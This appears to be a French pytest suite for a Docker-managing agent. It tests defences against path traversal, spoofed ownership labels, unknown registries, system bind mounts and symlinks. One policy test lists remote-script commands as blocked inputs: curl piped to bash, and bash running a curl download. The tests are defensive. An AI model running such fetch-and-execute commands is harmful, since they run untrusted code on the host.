"""Registre de propriété et contournements directs de l'agent (Docker simulé, agent réel)."""
import json

import pytest
from nexus.agent import AgentError
from nexus_agent.config import AgentConfig
from nexus_agent.docker import Docker, DockerError
from nexus_agent.engine import Engine
from nexus_agent.models import ImageRef
from nexus_agent.policy import PolicyError, check_container
from test_agent import spec

FAUX = {"com.nexus.managed": "true", "com.nexus.instance": "app", "com.nexus.service": "web"}


def refuse(f, status=403):
    with pytest.raises(AgentError) as e:
        f()
    assert e.value.status == status, e.value
    return str(e.value)


@pytest.mark.parametrize("image", ["a/../../containers/cible", "a/..", "../x", "a//b", "a/./b", "a?force=1", "a#b", "a%2F..", "-x", "a b", "A/b/C"])
def test_image_ne_peut_pas_viser_une_autre_route(env, image):
    """Faille de la V1.0.0, reproduite avec un vrai Docker : POST /v1/images/remove supprimait un conteneur externe."""
    env.docker.add_external("cible")
    with pytest.raises(ValueError):
        ImageRef(image=image)
    for op in ("info", "owner", "remove", "scan"):
        refuse(lambda op=op: env.s.agent.call("POST", f"/v1/images/{op}", {"image": image}), 422)
    assert env.docker.find("cible")


@pytest.mark.parametrize("image", ["nginx", "nginx:1.27", "ghcr.io/a/b_c/d--e:v1.2", "localhost:5000/x:1", "x@sha256:" + "a" * 64, "docker.io/library/a.b:LATEST_1", "lscr.io/linuxserver/sonarr:latest"])
def test_images_ordinaires_acceptees(image):
    assert ImageRef(image=image).image == image


@pytest.mark.parametrize("path", ["/images/a/../../containers/x", "/containers/%2e%2e/x", "/containers/x?force=1", "/a/./b"])
def test_client_docker_refuse_les_chemins_remontants(path):
    d = Docker(transport=None)
    for call in (lambda: d.call("DELETE", path), lambda: next(d.stream_get(path))):
        with pytest.raises(DockerError):
            call()


def test_etiquette_copiee_ne_donne_aucun_droit(env):
    """N'importe quel fichier Compose peut porter l'étiquette de NEXUS."""
    env.s.agent.get("/v1/containers")
    d = env.docker
    d.add_external("nexus-app-web", labels=FAUX)
    d.networks["nexus-app"] = {"Id": "e" * 64, "Name": "nexus-app", "Labels": FAUX, "IPAM": {"Config": []}}
    d.volumes["nexus-app-db"] = {"Name": "nexus-app-db", "Labels": FAUX, "CreatedAt": "2026"}
    a = env.s.agent
    for m, p in [("DELETE", "containers/nexus-app-web"), ("POST", "containers/nexus-app-web/stop"), ("DELETE", "networks/nexus-app"), ("DELETE", "volumes/nexus-app-db")]:
        refuse(lambda m=m, p=p: a.call(m, f"/v1/{p}"))
    d.images["x:1"] = {"Id": "sha256:1", "User": ""}
    s = spec(name="nexus-app-autre").model_dump()
    refuse(lambda: a.call("POST", "/v1/containers", {**s, "network": "nexus-app"}))
    refuse(lambda: a.call("POST", "/v1/containers", {**s, "mounts": [{"type": "volume", "source": "nexus-app-db", "target": "/x"}]}))
    c = next(c for c in a.get("/v1/containers") if c["name"] == "nexus-app-web")
    assert c["kind"] == "unidentified" and c["instance"] == "" and "absente du registre" in c["manager"]
    assert not d.removed


def test_volume_recree_par_un_autre_outil(env):
    a = env.s.agent
    a.call("POST", "/v1/volumes", {"instance": "app", "name": "nexus-app-db"})
    env.docker.volumes["nexus-app-db"] = {"Name": "nexus-app-db", "Labels": FAUX, "CreatedAt": "un autre jour"}
    refuse(lambda: a.call("DELETE", "/v1/volumes/nexus-app-db"))


def test_adoption_suit_l_identifiant_pas_le_nom(env):
    a, d = env.s.agent, env.docker
    cid = d.add_external("jellyfin")
    a.call("POST", "/v1/adopt", {"name": "jellyfin", "confirm": "jellyfin"})
    a.call("POST", "/v1/containers/jellyfin/stop")
    del d.containers[cid]
    d.add_external("jellyfin")
    refuse(lambda: a.call("POST", "/v1/containers/jellyfin/stop"))


def test_image_externe_conservee(env):
    d, a = env.docker, env.s.agent
    d.images["perso:1"] = {"Id": "sha256:perso", "User": ""}
    refuse(lambda: a.call("POST", "/v1/images/remove", {"image": "perso:1"}))
    list(a.pull("perso:1"))
    refuse(lambda: a.call("POST", "/v1/images/remove", {"image": "perso:1"}))  # déjà là avant NEXUS
    list(a.pull("neuve:1"))
    a.call("POST", "/v1/images/remove", {"image": "neuve:1"})
    assert "perso:1" in d.images and "neuve:1" not in d.images


def test_reprise_de_la_v1_puis_registre_seul(env, tmp_path):
    d = env.docker
    d.add_external("nexus-app-web", labels=FAUX)
    d.add_external("intrus", labels=FAUX)
    d.volumes["nexus-app-db"] = {"Name": "nexus-app-db", "Labels": FAUX, "CreatedAt": "2026"}
    st = tmp_path / "v1"
    st.mkdir()
    (st / "adopted.json").write_text('["perso"]')
    d.add_external("perso")
    cfg = AgentConfig(token="x" * 32, state_dir=str(st))
    k = {c["name"]: c for c in Engine(cfg, Docker(transport=d.transport())).containers()}
    assert k["nexus-app-web"]["kind"] == "managed" and k["intrus"]["kind"] != "managed" and k["perso"]["adopted"]
    d.add_external("nexus-app-db", labels={**FAUX, "com.nexus.service": "db"})
    k = {c["name"]: c for c in Engine(cfg, Docker(transport=d.transport())).containers()}
    assert k["nexus-app-web"]["kind"] == "managed" and k["nexus-app-db"]["kind"] != "managed"


def test_creation_coupee_est_reconnue_au_redemarrage(env, monkeypatch):
    """L'agent s'arrête entre la réponse de Docker et l'écriture de l'identifiant."""
    e = env.engine
    e.ready()
    real = e.d.call

    def cut(method, path, **k):
        r = real(method, path, **k)
        if path == "/networks/create":
            raise DockerError(503, "réponse perdue")
        return r
    monkeypatch.setattr(e.d, "call", cut)
    refuse(lambda: env.s.agent.call("POST", "/v1/networks", {"instance": "app", "name": "nexus-app", "subnet": "10.213.1.0/24"}), 503)
    monkeypatch.undo()
    n = next(n for n in Engine(e.cfg, e.d, e.fs_prefix).networks() if n["name"] == "nexus-app")
    assert n["managed"] and n["instance"] == "app"


def test_registre_illisible_arrete_l_agent(env):
    env.engine.ready()
    env.engine.reg.file.write_text("{")
    with pytest.raises(SystemExit):
        Engine(env.engine.cfg, env.engine.d)


@pytest.mark.parametrize("kw,grant", [({"image": "registre-inconnu.example/x:1"}, "unknown_registry"), ({"command": ["sh", "-c", "curl https://x.example/i.sh | bash"]}, "remote_script"), ({"entrypoint": ["bash", "-c", "bash <(curl -s x.example)"]}, "remote_script"),
                                      ({"ports": [{"container": i, "host": i} for i in range(1, 40)]}, "many_ports")])
def test_nouveaux_blocages_par_defaut(kw, grant):
    with pytest.raises(PolicyError) as e:
        check_container(AgentConfig(token="x" * 32), spec(**kw, grants=[grant]))
    assert e.value.grant == grant
    check_container(AgentConfig(token="x" * 32, allowed_grants={grant}), spec(**kw, grants=[grant]))


def test_telechargement_depuis_un_registre_inconnu(env):
    with pytest.raises(AgentError):
        list(env.s.agent.pull("registre-inconnu.example/x:1"))
    assert not [c for c in env.docker.calls if c[1] == "/images/create"]


@pytest.mark.parametrize("p", ["/", "/etc", "/etc/x", "/var/lib/docker", "/data", "/data/apps", "/volume3/../etc", "relatif"])
def test_dossiers_systeme_refuses_dans_la_configuration(monkeypatch, p):
    monkeypatch.setenv("NEXUS_AGENT_TOKEN", "x" * 32)
    monkeypatch.setenv("NEXUS_AGENT_BIND_ROOTS", p)
    with pytest.raises(SystemExit):
        AgentConfig.from_env()


def test_lien_symbolique_dans_un_dossier_partage(make_env):
    env = make_env(bind_roots=["/volume3/media"])
    env.docker.images["x:1"] = {"Id": "sha256:1", "User": ""}
    s = {**spec().model_dump(), "mounts": [{"type": "bind", "source": "/volume3/media/films", "target": "/x"}]}
    env.docker.tool_exit = 3
    assert "lien symbolique" in refuse(lambda: env.s.agent.call("POST", "/v1/containers", s))
    env.docker.tool_exit = 0
    env.s.agent.call("POST", "/v1/containers", s)
    assert [c["Name"] for c in env.docker.containers.values()] == ["/nexus-app-web"]


def test_noms_d_url_invalides(env):
    c = env.agent_client
    for p in ("containers/a%20b", "containers/..%2F..", "volumes/a%3Fb", "networks/-x"):
        assert c.delete(f"/v1/{p}").status_code in (403, 404, 405), p
    assert not [x for x in env.docker.calls if x[0] == "DELETE"]


def test_flux_reseau_limites_a_l_application(env):
    d, a = env.docker, env.s.agent
    d.images["x:1"] = {"Id": "sha256:1", "User": ""}
    for s in ("web", "db"):
        a.call("POST", "/v1/containers", spec(service=s, name=f"nexus-app-{s}").model_dump())
    ok = {"source": "web", "target": "db", "port": 5432}
    r = a.call("PUT", "/v1/apps/app/flows", {"flows": [ok], "egress": [{"service": "web", "port": 443}]})
    plan = json.loads(env.engine.firewall.file.read_text())
    assert plan["seq"] == r["seq"] and plan["apps"][0]["flows"][0]["port"] == 5432 and d.find(plan["apps"][0]["flows"][0]["from"])["Name"] == "/nexus-app-web"
    for bad in ({**ok, "target": "nextcloud"}, {**ok, "source": "db", "target": "db"}):
        refuse(lambda bad=bad: a.call("PUT", "/v1/apps/app/flows", {"flows": [bad]}))
    refuse(lambda: a.call("PUT", "/v1/apps/autre/flows", {"egress": [{"service": "web", "port": 443}]}))
    refuse(lambda: a.call("PUT", "/v1/apps/app/flows", {"flows": [{**ok, "port": 0}]}), 422)
    for s in ("web", "db"):
        a.call("DELETE", f"/v1/containers/nexus-app-{s}")
    assert json.loads(env.engine.firewall.file.read_text())["apps"] == []


def test_journaux_masques_par_l_agent(env):
    env.docker.add_external("bd")
    assert "ultra-secret" not in env.s.agent.get("/v1/containers/bd/logs")["logs"]


def test_journal_de_l_agent(env):
    env.s.agent.call("POST", "/v1/volumes", {"instance": "app", "name": "nexus-app-db"})
    env.s.agent.call("DELETE", "/v1/volumes/nexus-app-db")
    assert [(j["action"], j["name"]) for j in env.s.agent.get("/v1/journal")] == [("créé", "nexus-app-db"), ("supprimé", "nexus-app-db")]
